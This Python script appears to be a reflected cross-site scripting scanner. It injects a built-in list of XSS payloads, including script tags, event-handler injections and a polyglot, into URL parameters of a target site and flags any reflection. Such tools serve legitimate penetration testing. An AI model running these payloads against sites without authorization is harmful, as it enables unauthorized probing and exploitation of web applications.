#!/usr/bin/env python3
"""
XSS Scanner - Cross-Site Scripting vulnerability detector
"""
import requests
import argparse
from urllib.parse import urlencode, urlparse, parse_qs, urljoin
from html.parser import HTMLParser

# Disable SSL warnings
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# XSS Payloads (various contexts)
XSS_PAYLOADS = [
    # Basic
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>",
    "<body onload=alert(1)>",
    
    # Event handlers
    "<input onfocus=alert(1) autofocus>",
    "<select onfocus=alert(1) autofocus>",
    "<textarea onfocus=alert(1) autofocus>",
    "<iframe onload=alert(1)>",
    
    # Double encoding
    "%3Cscript%3Ealert(1)%3C/script%3E",
    
    # Case variations
    "<ScRiPt>alert(1)</ScRiPt>",
    
    # Without brackets
    "<img src=x onerror=\"alert(1)\">",
    
    # Polyglot
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>/\\x3e",
    
    # Template literals
    "${alert(1)}",
    "{{7*7}}",
    
    # Attribute escape
    "' autofocus onfocus=alert(1) x='",
    "\" autofocus onfocus=alert(1) x=\"",
    
    # JavaScript protocol
    "javascript:alert(1)",
    
    # Data URI
    "data:text/html,<script>alert(1)</script>"
]

class FormParser(HTMLParser):
    """Parse HTML for forms"""
    def __init__(self):
        super().__init__()
        self.forms = []
        self.current_form = None
        
    def handle_starttag(self, tag, attrs):
        attrs_dict = dict(attrs)
        
        if tag == 'form':
            self.current_form = {
                'action': attrs_dict.get('action', ''),
                'method': attrs_dict.get('method', 'get').upper(),
                'inputs': []
            }
        elif tag == 'input' and self.current_form is not None:
            self.current_form['inputs'].append({
                'name': attrs_dict.get('name', ''),
                'type': attrs_dict.get('type', 'text'),
                'value': attrs_dict.get('value', '')
            })
    
    def handle_endtag(self, tag):
        if tag == 'form' and self.current_form is not None:
            self.forms.append(self.current_form)
            self.current_form = None

def test_reflected_xss(url, param, payload):
    """Test if payload is reflected in response"""
    
    # Build test URL
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    params[param] = [payload]
    
    test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(params, doseq=True)}"
    
    try:
        response = requests.get(test_url, timeout=10, verify=False)
        
        # Check if payload appears in response
        if payload in response.text:
            # Further check if it's in dangerous context
            dangerous_contexts = [
                f">{payload}<",  # Between tags
                f"'{payload}",   # In attribute
                f"\"{payload}",  # In attribute
                f"={payload}",   # As attribute value
                payload + "</script>",  # Script context
            ]
            
            for context in dangerous_contexts:
                if context in response.text:
                    return {
                        'vulnerable': True,
                        'payload': payload,
                        'param': param,
                        'url': test_url,
                        'context': context
                    }
            
            # Reflected but maybe encoded
            return {
                'vulnerable': 'maybe',
                'payload': payload,
                'param': param,
                'url': test_url,
                'context': 'reflected (possibly encoded)'
            }
        
        return None
        
    except Exception as e:
        return None

def scan_url(url, params_to_test=None):
    """Scan URL for XSS vulnerabilities"""
    
    vulnerabilities = []
    
    # Get parameters from URL
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    
    if not params:
        print("[!] No parameters found in URL")
        return vulnerabilities
    
    # Select parameters to test
    if params_to_test:
        test_params = {k: v for k, v in params.items() if k in params_to_test}
    else:
        test_params = params
    
    print(f"[*] Testing {len(test_params)} parameter(s): {', '.join(test_params.keys())}")
    print(f"[*] Using {len(XSS_PAYLOADS)} XSS payloads\n")
    
    total_tests = len(test_params) * len(XSS_PAYLOADS)
    completed = 0
    
    for param in test_params:
        print(f"\n[*] Testing parameter: {param}")
        
        for payload in XSS_PAYLOADS:
            completed += 1
            print(f"[>] Progress: {completed}/{total_tests}", end='\r')
            
            result = test_reflected_xss(url, param, payload)
            
            if result:
                vulnerabilities.append(result)
                
                if result['vulnerable'] == True:
                    print(f"\n\033[91m[!!!] XSS FOUND!\033[0m")
                    print(f"  Parameter: {param}")
                    print(f"  Payload: {payload}")
                    print(f"  Context: {result['context']}")
                    print(f"  URL: {result['url'][:100]}...")
                elif result['vulnerable'] == 'maybe':
                    print(f"\n\033[93m[?] Possible XSS (reflected but encoded)\033[0m")
                    print(f"  Parameter: {param}")
                    print(f"  Payload: {payload}")
    
    return vulnerabilities

def main():
    parser = argparse.ArgumentParser(description="XSS Scanner")
    parser.add_argument("url", help="Target URL with parameters (e.g., http://site.com/search?q=test)")
    parser.add_argument("--params", help="Comma-separated parameters to test (default: all)")
    parser.add_argument("--payload", help="Test single custom payload")
    
    args = parser.parse_args()
    
    print("=" * 80)
    print("XSS Scanner - Cross-Site Scripting Detector")
    print("=" * 80)
    print(f"Target: {args.url}\n")
    
    # Parse parameters
    params = None
    if args.params:
        params = [p.strip() for p in args.params.split(',')]
    
    # Custom payload test
    if args.payload:
        XSS_PAYLOADS.clear()
        XSS_PAYLOADS.append(args.payload)
    
    # Scan
    results = scan_url(args.url, params)
    
    # Summary
    print("\n\n" + "=" * 80)
    confirmed = [r for r in results if r['vulnerable'] == True]
    possible = [r for r in results if r['vulnerable'] == 'maybe']
    
    if confirmed:
        print(f"\033[91m[!!!] Found {len(confirmed)} confirmed XSS vulnerabilities!\033[0m")
        print("\nVulnerable parameters:")
        for vuln in confirmed:
            print(f"  - {vuln['param']}: {vuln['payload']}")
    
    if possible:
        print(f"\n\033[93m[?] Found {len(possible)} possible XSS (reflected but might be encoded)\033[0m")
    
    if not results:
        print("[+] No XSS vulnerabilities detected")
        print("[*] This doesn't guarantee safety - manual testing recommended")
    
    print("=" * 80)

if __name__ == "__main__":
    main()
